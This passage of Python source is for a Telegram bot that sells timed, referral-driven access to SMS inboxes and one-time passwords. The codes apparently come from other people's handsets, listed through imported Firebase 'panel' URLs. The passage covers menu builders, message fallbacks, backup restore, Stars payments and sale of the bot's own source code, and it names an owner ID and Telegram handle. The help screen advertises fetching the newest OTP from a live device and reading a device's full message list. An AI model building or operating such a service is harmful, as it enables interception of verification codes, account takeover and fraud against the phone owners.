    "smshub": "chat", "mon": "eyes2", "stopmon": "alert",
    "acct": "hour", "ref": "gift", "home": "king", "help": "brain",
    "adm": "gear", "noop": "star",
}

ICON_WORD = (
    ("generate", "bolt"), ("regenerate", "sync"), ("retry", "sync"),
    ("rescan", "sync"), ("refresh", "sync"), ("reload", "sync"),
    ("pool", "dir"), ("node", "folder"), ("panel", "folder"),
    ("add", "folder"), ("broadcast", "mega"), ("share", "mega"),
    ("admin", "gear"), ("remove", "cross"), ("cancel", "cross"),
    ("delete", "cross"), ("stop", "alert"), ("prev", "prev"),
    ("next", "next"), ("back", "top"), ("home", "king"),
    ("copy key", "key"), ("copy otp", "key2"), ("copy number", "phone2"),
    ("copy link", "link"), ("copy sms", "chat"), ("copy", "key2"),
    ("inbox", "speech"), ("monitor", "eyes2"), ("sms", "chat"),
    ("number", "mobile"), ("access", "hour"), ("invite", "gift"),
    ("earn", "gift"), ("mini app", "launch"), ("open", "launch"),
    ("help", "brain"), ("stats", "chart"), ("open app", "launch"),
)


def _auto_icon(data: str = None, copy: str = None, webapp: str = None,
               text: str = "") -> str:
    if webapp:
        return "launch"
    head = str(data or "").split(":")[0].lower()
    if head in ICON_FOR:
        return ICON_FOR[head]
    low = str(text or "").lower()
    for word, name in ICON_WORD:
        if word in low:
            return name
    if copy:
        return "key2"
    return "spark"


STYLE: dict[str, str] = {
    "primary": "primary", "info": "primary", "gold": "primary",
    "success": "success", "lime": "success", "on": "success",
    "danger": "danger", "warn": "danger", "off": "danger",
}

ICON_TONE: dict[str, str] = {}
for _n in ("bolt", "zap", "zap2", "rocket", "rocket2", "launch", "gift",
           "giftbox", "check", "check2", "tick", "tick2", "ok", "ok2",
           "verified", "verify", "crown", "crown2", "key", "key2",
           "money", "money3", "moneybag", "money_fly", "moneyfly",
           "cash", "cashbag", "dollar", "hundred", "gem", "gem2",
           "diamond", "diamond2", "star", "star2", "sparkle", "spark",
           "fire", "fire2", "hot", "heart", "love", "like", "thumb",
           "top", "free", "chat", "speech", "eyes", "eyes2", "look",
           "green", "unlock", "plug", "sim"):
    ICON_TONE[_n] = "success"
for _n in ("cross", "alert", "warn", "warn2", "bang", "lock", "red",
           "angry", "dead", "skull", "gun", "boom", "dislike", "unamused",
           "grimace", "clown"):
    ICON_TONE[_n] = "danger"

TONE: dict[str, str] = {k: "" for k in STYLE}
GLYPH: dict[str, str] = {}


def glyph(name: str, fallback: str = "") -> str:
    return fallback


def B(text: str, data: str = None, *, url: str = None, copy: str = None,
      icon: str = None, webapp: str = None, tone: str = None) -> dict:
    if not icon:
        icon = _auto_icon(data, copy, webapp, text)
    btn = {"text": str(text)[:64]}
    if data is not None:
        btn["callback_data"] = data
    if url:
        btn["url"] = url
    if copy:
        btn["copy_text"] = {"text": copy[:256]}
    if webapp and webapp.startswith("https://"):
        btn["web_app"] = {"url": webapp}
    e = EMOJI.get(icon or "") or EMOJI.get("arrow")
    if e and PREMIUM.get("icons"):
        btn["icon_custom_emoji_id"] = e[0]
    if tone:
        st = STYLE.get(tone)
        if st:
            btn["style"] = st
        btn["_t"] = 1
    else:
        btn["style"] = STYLE["primary"]
    return btn


def KB(rows: list[list[dict]]) -> dict:
    explicit = any(b.get("_t") for row in rows for b in row)
    if not explicit:
        admin = any(str(b.get("callback_data") or "").startswith("adm")
                    for row in rows for b in row)
        if admin:
            for row in rows:
                for b in row:
                    b["style"] = STYLE["primary"]
        else:
            tone_rows(rows)
    clean = []
    for row in rows:
        keep = []
        for b in row:
            b.pop("_t", None)
            if (b.get("callback_data") or b.get("url") or b.get("web_app")
                    or b.get("copy_text")):
                keep.append(b)
        if keep:
            clean.append(keep)
    return {"inline_keyboard": clean}


def icon(name: str):
    e = EMOJI.get(name)
    return e[0] if e else None


def _strip_icons(rows):
    out = []
    for row in rows:
        keep = []
        for b in row:
            b = dict(b)
            b.pop("icon_custom_emoji_id", None)
            keep.append(b)
        out.append(keep)
    return out


async def probe_premium(owner_id: int = 0) -> dict:
    ids = sorted({v[0] for v in EMOJI.values()})
    for i in range(0, len(ids), 200):
        res = await tg("getCustomEmojiStickers", custom_emoji_ids=ids[i:i + 200])
        for st in res.get("result") or []:
            cid = st.get("custom_emoji_id")
            if cid:
                EMOJI_OK.add(cid)
                EMOJI_BY_ID[cid] = st.get("emoji") or ""
    if not EMOJI_OK:
        PREMIUM["text"] = PREMIUM["icons"] = False
    probe_id = next(iter(sorted(EMOJI_OK)), None)
    if probe_id and owner_id:
        body = '<tg-emoji emoji-id="%s">%s</tg-emoji>' % (
            probe_id, EMOJI_BY_ID.get(probe_id) or "\u2705")
        kb = {"inline_keyboard": [[{"text": "\u00b7", "callback_data": "noop",
                                    "icon_custom_emoji_id": probe_id}]]}
        res = await tg("sendMessage", chat_id=owner_id, text=body, parse_mode="HTML",
                       disable_notification=True, reply_markup=kb)
        if res.get("ok"):
            await tg("deleteMessage", chat_id=owner_id,
                     message_id=res["result"]["message_id"])
        else:
            low = str(res.get("description", "")).lower()
            r2 = await tg("sendMessage", chat_id=owner_id, text=body,
                          parse_mode="HTML", disable_notification=True)
            if r2.get("ok"):
                PREMIUM["icons"] = False
                await tg("deleteMessage", chat_id=owner_id,
                         message_id=r2["result"]["message_id"])
            elif "custom_emoji" in low or "entity" in low or "emoji" in low:
                PREMIUM["text"] = PREMIUM["icons"] = False
    PREMIUM["checked"] = True
    try:
        _write_json(os.path.join(DATA_DIR, "ui.json"),
                    {"text": PREMIUM["text"], "icons": PREMIUM["icons"],
                     "emoji": len(EMOJI_OK)})
    except Exception:
        pass
    log("premium emoji: text=%s icons=%s (%d ids)"
        % (PREMIUM["text"], PREMIUM["icons"], len(EMOJI_OK)))
    return PREMIUM


def _admin_ctx():
    return {
    "DATA_DIR": DATA_DIR, "BASE_DIR": BASE_DIR, "OWNER_ID": OWNER_ID,
    "OWNER_IDS": list(OWNER_IDS), "is_owner": is_owner,
    "FREE_HOURS": FREE_HOURS, "MAX_NODES": MAX_NODES, "API_BASE": API_BASE,
    "B": B, "KB": KB, "pe": pe, "bar": bar, "RULE": RULE,
    "tg": tg, "log": log, "http": http, "outbound_proxy": outbound_proxy,
    "PREMIUM": PREMIUM, "EMOJI": EMOJI, "_cache": _cache,
    "load_users": load_users, "get_user": get_user, "upsert_user": upsert_user,
    "load_nodes": load_nodes, "save_nodes": save_nodes, "remove_node": remove_node,
    "extract_nodes": extract_nodes, "add_nodes": add_nodes,
    "load_keys": load_keys, "save_keys": save_keys,
    "issue_key": issue_key, "make_custom_key": make_custom_key,
    "custom_keys": custom_keys, "revoke_key": revoke_key,
    "key_status": key_status, "normalize_key": normalize_key,
    "refresh_cache": refresh_cache, "run_coro": run_coro,
    "merge_nodes_now": merge_nodes_now, "kick_refresh": _kick_refresh,
    "fmt_hours": fmt_hours, "fmt_remaining": fmt_remaining,
    "app_link": app_link, "ref_link": ref_link,
    "access_state": access_state, "extend_user": extend_user,
    "reset_user": reset_user, "display_key": display_key,
    "find_key_by_user": find_key_by_user, "save_users": save_users,
    "node_id": node_id, "node_label": node_label,
    "_device_list": _device_list, "_shape": _shape,
    "get_cfg": get_cfg, "set_cfg": set_cfg,
    "backup_cfg": backup_cfg, "backup_cfg_set": backup_cfg_set,
    "backup_targets": backup_targets, "next_backup_at": next_backup_at,
    "build_backup_zip": build_backup_zip, "run_backup_now": run_backup_now,
    "backup_hours": backup_hours,
    "tone_rows": tone_rows, "SUPPORT_BLOCK": SUPPORT_BLOCK,
    "confirm_ref": None,
    "fleet_stats": fleet_stats, "publish_access": publish_access,
    "force_join_public": force_join_public,
    "check_join": lambda uid: (FLEET.check_user(int(uid)) if FLEET else (True, [])),
    "invoice": None, "deliver_source": None,
    "BRAND": BRAND,
    }


ADMIN_CTX = None
FLEET = None


def fleet_init():
    global FLEET
    if FLEET is not None:
        return FLEET
    FLEET = fleet_ext.Fleet({
        "DATA_DIR": DATA_DIR, "BRAND": BRAND, "BOT_TOKEN": BOT_TOKEN,
        "KEY_MIRROR": KEY_MIRROR, "FLEET_NS": FLEET_NS, "log": log,
        "load_nodes": load_nodes, "load_users": load_users,
        "upsert_user": upsert_user, "load_keys": load_keys,
        "current_key": current_key, "node_id": node_id,
        "scan_all": scan_all, "run_coro": run_coro,
        "clean_number": clean_number, "pick": pick,
        "_key_hash": _key_hash, "access_id": access_id,
        "access_uid": access_uid, "display_key": display_key,
        "normalize_key": normalize_key, "panel": None,
    })
    return FLEET


def fleet_stats() -> dict:
    try:
        if FLEET is not None:
            return FLEET.snapshot()
    except Exception:
        pass
    return {"pt": len(load_nodes()), "po": 0, "pf": len(load_nodes()),
            "dt": 0, "do": 0, "df": 0, "prog": 0, "at": 0}


def publish_access(uid, ok, missing=None):
    try:
        if FLEET is None or not MIRROR_PUBLISH:
            return
        key = current_key(int(uid))
        if key:
            FLEET.publish_access(key, bool(ok), missing or [], int(uid))
    except Exception as exc:
        log("publish_access: %s" % str(exc)[:100])


def force_join_public():
    try:
        if FLEET is not None and MIRROR_PUBLISH:
            FLEET.publish_fj()
    except Exception:
        pass


def build_source_zip() -> str:
    import zipfile
    out = os.path.join(DATA_DIR, "paga_source.zip")
    scrub = [
        (re.compile(r'\d{8,10}:[A-Za-z0-9_\-]{30,}'), "YOUR_BOT_TOKEN_HERE"),
        (re.compile(r'BOT_TOKEN\s*=\s*os\.environ\.get\(\s*"BOT_TOKEN",\s*"[^"]*"'),
         'BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE"'),
    ]
    wanted = ["app.py", "admin_ext.py", "otp_ext.py", "fleet_ext.py",
              "rich_ext.py", "rich_ui.py", "index.html",
              "requirements.txt", "README_PANEL.md", "OTP_FEATURES.md"]
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for name in wanted:
            path = os.path.join(BASE_DIR, name)
            if not os.path.isfile(path):
                continue
            if name.endswith(".py"):
                body = open(path, encoding="utf-8", errors="replace").read()
                for pat, rep in scrub:
                    body = pat.sub(rep, body)
                zf.writestr(name, body)
            else:
                zf.write(path, name)
        zf.writestr("RUN.txt",
                    "PagaLxOTP Ai -- run guide\n"
                    "=========================\n\n"
                    "Owner: 𝙏𝙃𝙀 𝙀𝙍𝙀𝙉 𝙀𝙍𝘼 (@TheErenEra)\n"
                    "Bot:   @PagaLOtpAi\n\n"
                    "1) pip install -r requirements.txt\n"
                    "2) put your token in app.py (BOT_TOKEN) or export BOT_TOKEN\n"
                    "3) export OWNER_ID=8174936562\n"
                    "4) python3 app.py\n\n"
                    "The admin console opens with /admin.\n")
    return out


class Bot:
    def __init__(self):
        self.me = {}
        self.offset = 0
        self.state = {}
        self.maps = {}
        self.monitors = {}
        self.kb_sent = set()
        self.running = True
        global ADMIN_CTX
        ADMIN_CTX = _admin_ctx()
        ADMIN_CTX["invoice"] = self.invoice
        ADMIN_CTX["deliver_source"] = self.deliver_source
        ADMIN_CTX["confirm_ref"] = self.confirm_referral
        self.panel = admin_ext.Panel(self, ADMIN_CTX)
        global _PANEL_REF
        _PANEL_REF = self.panel
        try:
            if FLEET is not None:
                FLEET.c["panel"] = self.panel
                if MIRROR_PUBLISH:
                    threading.Thread(target=FLEET.publish_fj, daemon=True).start()
        except Exception:
            pass
        try:
            self.rich = rich_ext.Tour(self, rich_ext.ctx_from(globals()))
        except Exception as _exc:
            log("rich tour disabled: %s" % _exc)
            self.rich = None
        try:
            rich_ui.bind(tg=tg, pe=pe, kb=KB, rule=RULE,
                         banner_url=BANNER_URL, log=log)
        except Exception as _exc:
            log("rich_ui bind failed: %s" % _exc)

    async def _heal(self, res, payload, rows, method):
        desc = str(res.get("description", "")).lower()
        if res.get("ok"):
            return res
        text_bad = ("custom_emoji" in desc or "entity" in desc
                    or "can't parse" in desc or "unsupported" in desc)
        btn_bad = ("button" in desc or "icon" in desc or "emoji" in desc
                   or "web_app" in desc)
        if text_bad and PREMIUM["text"]:
            PREMIUM["text"] = False
            payload["text"] = plain(payload.get("text", ""))
            res = await tg(method, **payload)
        if not res.get("ok") and rows and PREMIUM["icons"] and btn_bad:
            PREMIUM["icons"] = False
            payload["reply_markup"] = KB(_strip_icons(rows))
            res = await tg(method, **payload)
        if not res.get("ok") and rows and any("style" in b for r in rows for b in r):
            flat = []
            for r in rows:
                row = []
                for b in r:
                    b = dict(b)
                    b.pop("style", None)
                    row.append(b)
                flat.append(row)
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        if not res.get("ok") and rows and any("copy_text" in b for r in rows for b in r):
            flat = []
            for r in rows:
                row = []
                for b in r:
                    b = dict(b)
                    if "copy_text" in b:
                        b.pop("copy_text", None)
                        row.append({"text": b.get("text", "\u00b7"),
                                    "callback_data": "noop"})
                    else:
                        row.append(b)
                flat.append(row)
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        # A dead / mis-typed web_app url (t.me/<bot>/<app> that does not exist)
        # makes Telegram reject the WHOLE message with 400 BUTTON_URL_INVALID.
        # Drop the web_app buttons and keep the menu alive.
        if not res.get("ok") and rows and any("web_app" in b for r in rows for b in r):
            flat = []
            for r in rows:
                row = []
                for b in r:
                    b = dict(b)
                    if "web_app" in b:
                        b.pop("web_app", None)
                        b.pop("icon_custom_emoji_id", None)
                        b["callback_data"] = "noop"
                        b["text"] = str(b.get("text") or "\u00b7")[:40]
                    row.append(b)
                flat.append(row)
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        # still failing -> ship the text alone, buttons are optional, the
        # answer is not.
        if not res.get("ok") and rows:
            payload.pop("reply_markup", None)
            res = await tg(method, **payload)
        if not res.get("ok"):
            payload["text"] = plain(payload.get("text", ""))
            payload["parse_mode"] = "HTML"
            res = await tg(method, **payload)
        return res

    async def send(self, chat_id, text, rows=None, *, reply_to=None,
                   disable_preview=True, edit_id=None):
        payload = {
            "chat_id": chat_id, "text": text, "parse_mode": "HTML",
            "disable_web_page_preview": disable_preview,
        }
        if rows:
            payload["reply_markup"] = KB(rows)
        if reply_to:
            payload["reply_to_message_id"] = reply_to
        if edit_id:
            payload["message_id"] = edit_id
            res = await tg("editMessageText", **payload)
            if res.get("ok") or "not modified" in str(res.get("description", "")).lower():
                return res
            payload.pop("message_id", None)
        res = await tg("sendMessage", **payload)
        res = await self._heal(res, payload, rows, "sendMessage")
        if not res.get("ok"):
            res = await self._last_resort(chat_id, text, edit_id=edit_id)
        self._remember(chat_id, res)
        return res

    async def _last_resort(self, chat_id, text, edit_id=None):
        """Send the raw text if every rich variant was rejected.

        Without this a bad button (web_app / custom emoji) makes Telegram
        reject the message and the chat looks completely dead - that is what
        silently killed /start while /help kept working.
        """
        body = plain(text or "") or "\u00b7"
        body = re.sub(r"</?(?:b|i|u|s|code|pre|a|blockquote|tg-spoiler)"
                      r"(?:\s[^<>]{0,120})?>", "", body)
        if len(body) > 3900:
            body = body[:3900] + "\u2026"
        payload = {"chat_id": chat_id, "text": body,
                   "disable_web_page_preview": True}
        if edit_id:
            sent = await tg("editMessageText", message_id=edit_id, **payload)
            if sent.get("ok"):
                return sent
        sent = await tg("sendMessage", **payload)
        if not sent.get("ok"):
            log("delivery failed chat=%s: %s"
                % (chat_id, str(sent.get("description"))[:140]))
        return sent

    def _remember(self, chat_id, res):
        if res.get("ok") and res.get("result"):
            self.maps.setdefault("msg", {})[(chat_id, res["result"].get("message_id"))] = True

    async def clear_kb(self, chat_id, uid, force: bool = False):
        if not uid:
            return
        if not force and uid in self.kb_sent:
            return
        try:
            res = await tg("sendMessage", chat_id=chat_id, text="\u00b7",
                           reply_markup={"remove_keyboard": True},
                           disable_notification=True)
            if res.get("ok"):
                self.kb_sent.add(uid)
                mid = (res.get("result") or {}).get("message_id")
                if mid:
                    try:
                        await tg("deleteMessage", chat_id=chat_id, message_id=mid)
                    except Exception:
                        pass
        except Exception as exc:
            log("keyboard remove error: %s" % str(exc)[:90])

    async def edit(self, chat_id, message_id, text, rows=None):
        payload = {"chat_id": chat_id, "message_id": message_id, "text": text,
                   "parse_mode": "HTML", "disable_web_page_preview": True}
        if rows:
            payload["reply_markup"] = KB(rows)
        res = await tg("editMessageText", **payload)
        if res.get("ok") or "not modified" in str(res.get("description", "")).lower():
            return res
        payload.pop("message_id", None)
        res = await self._heal(res, payload, rows, "sendMessage")
        self._remember(chat_id, res)
        return res

    async def answer(self, cid, text="", alert=False):
        return await tg("answerCallbackQuery", callback_query_id=cid,
                        text=text[:200], show_alert=alert)

    async def delete(self, chat_id, message_id):
        return await tg("deleteMessage", chat_id=chat_id, message_id=message_id)

    async def send_media(self, chat_id, media, caption="", rows=None):
        kind = (media or {}).get("type") or "document"
        method = {"video": "sendVideo", "photo": "sendPhoto",
                  "document": "sendDocument",
                  "animation": "sendAnimation"}.get(kind, "sendDocument")
        field = {"video": "video", "photo": "photo",
                 "document": "document",
                 "animation": "animation"}.get(kind, "document")
        payload = {"chat_id": chat_id, field: media.get("file_id")}
        if caption:
            payload["caption"] = caption
            payload["parse_mode"] = "HTML"
        if rows:
            payload["reply_markup"] = KB(rows)
        res = await tg(method, **payload)
        if not res.get("ok") and rows and any("style" in b for r in rows for b in r):
            flat = [[{k: v for k, v in b.items() if k != "style"} for b in r]
                    for r in rows]
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        if not res.get("ok") and rows and any("copy_text" in b for r in rows for b in r):
            flat = [[({k: v for k, v in b.items() if k != "copy_text"}
                      if "copy_text" in b else b) for b in r] for r in rows]
            payload["reply_markup"] = KB(flat)
            res = await tg(method, **payload)
        return res

    async def restore_backup(self, chat_id, uid, doc) -> bool:
        if not is_owner(uid) or not doc:
            return False
        name = str(doc.get("file_name") or "snapshot.zip")
        if not name.lower().endswith(".zip"):
            return False
        fid = doc.get("file_id")
        if not fid:
            return False
        import shutil
        import zipfile
        folder = os.path.join(DATA_DIR, "backups")
        os.makedirs(folder, exist_ok=True)
        tmp = os.path.join(folder, "restore-%s.zip" % int(time.time()))
        note = await self.send(
            chat_id, "%s <b>RESTORE STARTED</b>\n<blockquote>reading "
                    "<code>%s</code>...</blockquote>" % (
                        pe("sync", "\U0001f504"), name[:60]))
        mid = ((note or {}).get("result") or {}).get("message_id")
        try:
            info = await tg("getFile", file_id=fid)
            if not info.get("ok"):
                raise RuntimeError(str(info.get("description"))[:150])
            fpath = (info.get("result") or {}).get("file_path") or ""
            if not fpath:
                raise RuntimeError("telegram did not return a file path")
            url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, fpath)
            sess = await http()
            async with sess.get(url, proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=300)) as resp:
                if resp.status != 200:
                    raise RuntimeError("download failed (%s)" % resp.status)
                with open(tmp, "wb") as fh:
                    while True:
                        chunk = await resp.content.read(262144)
                        if not chunk:
                            break
                        fh.write(chunk)
                        if fh.tell() > 300 * 1024 * 1024:
                            raise RuntimeError("snapshot is too large")
            with zipfile.ZipFile(tmp) as z:
                members = [n for n in z.namelist()
                           if os.path.basename(n) == n and n in BACKUP_MEMBERS]
                if not members:
                    raise RuntimeError("no database files inside this archive")
                safety = build_backup_zip("pre-restore")
                for n in members:
                    with z.open(n) as src, open(os.path.join(DATA_DIR, n),
                                                "wb") as dst:
                        shutil.copyfileobj(src, dst)
            try:
                load_cfg()
            except Exception:
                pass
            try:
                _cache["devices"] = {}
                _cache["nodes"] = {}
                _cache["at"] = 0
            except Exception:
                pass
            users = len(load_users())
            keys = len(load_keys())
            log("restore complete from %s (%s files)" % (name, len(members)))
            text = ("%s <b>RESTORE COMPLETE</b>\n%s\n<blockquote>"
                    "users <b>%d</b>\nkeys <b>%d</b>\n"
                    "files <code>%s</code>\n\n"
                    "the previous state was saved as "
                    "<code>%s</code></blockquote>") % (
                pe("check", "\u2705"), RULE, users, keys,
                ", ".join(members), os.path.basename(safety))
            rows = [[B("Admin", "adm", icon="gear"),
                     B("Home", "home", icon="king")]]
            if mid:
                return bool(await self.edit(chat_id, mid, text, rows)) or True
            return bool(await self.send(chat_id, text, rows)) or True
        except Exception as exc:
            log("restore failed: %s" % exc)
            text = ("%s <b>RESTORE FAILED</b>\n<blockquote>%s</blockquote>"
                    % (pe("alert", "\u2757"), str(exc)[:200]))
            rows = [[B("Admin", "adm", icon="gear")]]
            if mid:
                await self.edit(chat_id, mid, text, rows)
            else:
                await self.send(chat_id, text, rows)
            return True
        finally:
            try:
                os.remove(tmp)
            except Exception:
                pass

    async def ingest_doc(self, chat_id, uid, doc) -> bool:
        if not is_owner(uid) or not doc:
            return False
        name = str(doc.get("file_name") or "").lower()
        if not name.endswith((".txt", ".json", ".html", ".csv", ".md", ".log")):
            return False
        fid = doc.get("file_id")
        if not fid:
            return False
        try:
            info = await tg("getFile", file_id=fid)
            if not info.get("ok"):
                raise RuntimeError(str(info.get("description"))[:120])
            fpath = (info.get("result") or {}).get("file_path") or ""
            if not fpath:
                raise RuntimeError("no file path")
            url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, fpath)
            sess = await http()
            async with sess.get(url, proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=120)) as resp:
                if resp.status != 200:
                    raise RuntimeError("download %s" % resp.status)
                raw = await resp.content.read(6 * 1024 * 1024)
            text = raw.decode("utf-8", "ignore")
            found = extract_nodes(text)
            if not found:
                await self.send(chat_id,
                                "%s <b>NO PANELS IN THAT FILE</b>\n"
                                "<blockquote><code>%s</code> had no firebase "
                                "urls.</blockquote>" % (
                                    pe("dir", "\U0001f52e"), name[:40]),
                                [[B("Admin", "adm", icon="gear")]])
                return True
            added, total = add_nodes(found)
            await self.send(chat_id,
                            "%s <b>PANELS IMPORTED</b>\n\n<blockquote>file %s\n"
                            "found %d\nnew %d\ntotal %d\n\n<i>Scanning the new "
                            "panels now.</i></blockquote>" % (
                                pe("folder", "\U0001f4c1"), name[:40],
                                len(found), added, total),
                            [[B("Node Health", "adm:on", icon="dir"),
                              B("Admin", "adm", icon="gear")]])
            threading.Thread(target=merge_nodes_now, args=(found,),
                             daemon=True).start()
            return True
        except Exception as exc:
            log("ingest failed: %s" % exc)
            await self.send(chat_id,
                            "%s <b>IMPORT FAILED</b>\n<blockquote>%s</blockquote>" % (
                                pe("alert", "\u2757"), str(exc)[:160]),
                            [[B("Admin", "adm", icon="gear")]])
            return True

    async def invoice(self, chat_id, uid, stars, title, desc, payload):
        stars = max(1, int(stars or 0))
        return await tg(
            "sendInvoice", chat_id=chat_id, title=title[:32],
            description=desc[:255], payload=payload,
            provider_token="", currency="XTR",
            prices=[{"label": title[:32], "amount": stars}],
            start_parameter="pay-%d" % int(uid or 0))

    async def paid(self, msg):
        chat_id = (msg.get("chat") or {}).get("id")
        uid = (msg.get("from") or {}).get("id") or 0
        pay = msg.get("successful_payment") or {}
        payload = str(pay.get("invoice_payload") or "")
        stars = int(pay.get("total_amount") or 0)
        log("payment uid=%s stars=%s payload=%s" % (uid, stars, payload))
        if payload.startswith("src"):
            return await self.deliver_source(chat_id, uid, stars)
        return await self.send(chat_id,
                               "%s <b>PAYMENT RECEIVED</b>\n%s\n"
                               "<blockquote>%d \u2b50 received. Thank you."
                               "</blockquote>" % (
                                   pe("check", "\u2705"), RULE, stars),
                               [[B("Home", "home", icon="king")]])

    async def deliver_source(self, chat_id, uid, stars=0):
        try:
            path = build_source_zip()
        except Exception as exc:
            log("source zip failed: %s" % exc)
            return await self.send(chat_id,
                                   "%s <b>DELIVERY ERROR</b>\n<blockquote>%s"
                                   "</blockquote>" % (pe("alert", "\u2757"),
                                                      str(exc)[:200]),
                                   [[B("Retry", "u:src", icon="sync")]])
        try:
            self.panel.q("INSERT INTO orders(uid,kind,amount,status,created) "
                         "VALUES(?,?,?,?,?)",
                         (uid, "source", int(stars), "paid", int(time.time())))
        except Exception:
            pass
        caption = (
            "%s <b>%s \u2014 SOURCE CODE</b>\n%s\n<blockquote>"
            "paid <b>%d\u2b50</b>\n"
            "your uid <code>%s</code>\n\n"
            "Everything you need is inside: <code>app.py</code>, "
            "<code>admin_ext.py</code>, <code>otp_ext.py</code>, the mini app "
            "and the run guide. Your token is stripped \u2014 drop in your own."
            "</blockquote>" % (pe("gem", "\U0001f48e"), BRAND, RULE, int(stars), uid))
        res = await self.panel.send_doc(chat_id, path, caption)
        try:
            os.remove(path)
        except Exception:
            pass
        if not res.get("ok"):
            return await self.send(chat_id,
                                   "%s <b>FILE FAILED</b>\n<blockquote>%s"
                                   "</blockquote>" % (
                                       pe("alert", "\u2757"),
                                       str(res.get("description"))[:200]),
                                   [[B("Retry", "u:src", icon="sync")]])
        try:
            await self.send(OWNER_ID,
                            "%s <b>SOURCE SOLD</b>\n<blockquote>uid <code>%s"
                            "</code>\n<b>%d\u2b50</b></blockquote>" % (
                                pe("money", "\U0001f4b0"), uid, int(stars)),
                            [[B("Orders", "adm:payout", icon="moneyout")]])
        except Exception:
            pass
        return res

    def access(self, uid: int) -> dict:
        state = access_state(uid)
        if not state["started"]:
            start_access(uid)
            state = access_state(uid)
        return state

    async def expired(self, chat_id, uid, edit_id=None):
        text = (
            "%s <b>ACCESS WINDOW CLOSED</b>\n"
            "%s\n"
            "<blockquote>Your free <b>%s hour</b> window has finished.\n"
            "%s Invite a friend \u2014 every new friend re-opens a fresh "
            "<b>%s hour</b> window.</blockquote>\n"
            "%s %s\n"
            "%s <code>%s</code>"
        ) % (pe("hour", "\u23f3"), RULE, fmt_hours(FREE_HOURS),
             pe("gift", "\U0001f381"), fmt_hours(FREE_HOURS),
             RULE, "Invite link below", RULE, ref_link(uid))
        rows = [[B("Invite Friends", "ref", icon="gift", tone="success"),
                 B("My Access", "acct", icon="hour")],
                [B("Home", "home", icon="king")]]
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def confirm_referral(self, chat_id, uid):
        text = ("%s <b>REFER A FRIEND</b>\n%s\n<blockquote>"
                "Send them your link. When they open the bot and verify their "
                "key, you both get <b>+%d minutes</b>.</blockquote>\n\n"
                "%s <code>%s</code>") % (
            pe("gift", "\U0001f381"), RULE, REF_BONUS_MINUTES, RULE, ref_link(uid))
        rows = [[B("Copy Link", copy=ref_link(uid), icon="link"),
                 B("Share", url=share_url(uid), icon="mega", tone="success")],
                [B("My Access", "acct", icon="hour"),
                 B("Home", "home", icon="king")]]
        return await self.send(chat_id, text, rows)

    async def home(self, chat_id, uid, text_in="", edit_id=None, _welcome=False):
        try:
            state = self.access(uid)
            rec = get_user(uid) or upsert_user(uid)
            key = display_key(uid)
            if state["valid"]:
                left = fmt_remaining(state["remaining"])
                badge = "%s <b>Active</b> \u00b7 %s" % (pe("check", "\u2705"), left)
            else:
                badge = "%s <b>Window closed</b>" % pe("alert", "\u2757")
            text = (
                "<b>%s</b>\n%s\n"
                "<blockquote>%s <b>%s</b>\n"
                "%s <b>%s</b>\n"
                "%s <b>%s</b></blockquote>\n"
                "<b>Your key</b>\n"
                "%s <code>%s</code>\n"
                "%s"
            ) % (
                BRAND.upper(), RULE,
                pe("person", "\U0001f464"), (rec.get("first_name") or "Operator")[:20],
                pe("hour", "\u23f3"), badge,
                pe("key", "\U0001f511"), key,
                RULE, key, RULE,
            )
            if _welcome and SUPPORT_BLOCK:
                text += "\n\n" + SUPPORT_BLOCK
            rows = []
            if state["valid"]:
                rows += [
                    [B("Generate OTP", "gen", icon="bolt", tone="success"),
                     B("OTP Pool", "pl", icon="dir")],
                    [B("Device List", "dv", icon="phone2"),
                     B("SMS Inbox", "smshub", icon="chat")],
                    [B("My Access", "acct", icon="hour"),
                     B("Invite & Earn", "ref", icon="gift")],
                ]
            else:
                rows += [
                    [B("Invite & Earn", "ref", icon="gift", tone="success"),
                     B("My Access", "acct", icon="hour")],
                ]
            rows.append([
                B("Open App", webapp=OPEN_APP_URL, icon="launch", tone="success"),
                B("Help", "help", icon="brain"),
            ])
            rows.append([
                B("Mini App", webapp=app_link(uid), icon="launch", tone="success"),
            ])
            if is_owner(uid):
                rows.append([B("Admin Console", "adm", icon="gear", tone="danger")])
            return await self.send(chat_id, text, rows, edit_id=edit_id)
        except Exception as exc:
            log("home error: %s" % str(exc)[:140])
            return await self.send(
                chat_id,
                "<b>%s</b>\n<blockquote>Welcome, operator.\nUse /help or /menu "
                "to continue.</blockquote>" % BRAND.upper(),
                [[B("Menu", "home", icon="king")]],
                edit_id=edit_id)

    async def help_screen(self, chat_id, uid, edit_id=None):
        text = (
            "%s <b>%s \u2014 HELP</b>\n%s\n"
            "<blockquote>"
            "%s <b>Generate OTP</b> \u2014 pick a live handset, fetch its newest OTP.\n"
            "%s <b>OTP Pool</b> \u2014 search the scanned panel pool.\n"
            "%s <b>Device List</b> \u2014 browse every handset online right now.\n"
            "%s <b>SMS Inbox</b> \u2014 full message list for one device.\n"
            "%s <b>My Access</b> \u2014 your key, timer and referral link.\n\n"
            "Need help? %s"
            "</blockquote>\n%s"
        ) % (
            pe("brain", "\U0001f9e0"), BRAND, RULE,
            pe("bolt", "\u26a1"), pe("dir", "\U0001f52e"),
            pe("phone2", "\U0001f4f2"), pe("chat", "\U0001f4ac"),
            pe("hour", "\u23f3"), SUPPORT_BLOCK, RULE,
        )
        rows = [[B("Home", "home", icon="king"),
                 B("Support", "u:support", icon="chat")]]
        return await self.send(chat_id, text, rows, edit_id=edit_id)

    async def show_devices(self, chat_id, uid, mode="all", page=0, q="", edit_id=None):
        devices, cache = _device_list()
        items = devices
        if mode == "online":
            items = [d for d in items if d["online"]]
        elif mode == "numbers":
            items = [d for d in items if d["number"]]
        if q:
            ql = q.lower()
            items = [d for d in items if ql in d["number"] or ql in d["name"].lower()
                     or ql in d["panel"].lower()]
        items = sorted(items, key=lambda d: (not d["online"], not bool(d["number"]),
                                             -int(d["battery"] or 0)))
        per = 8
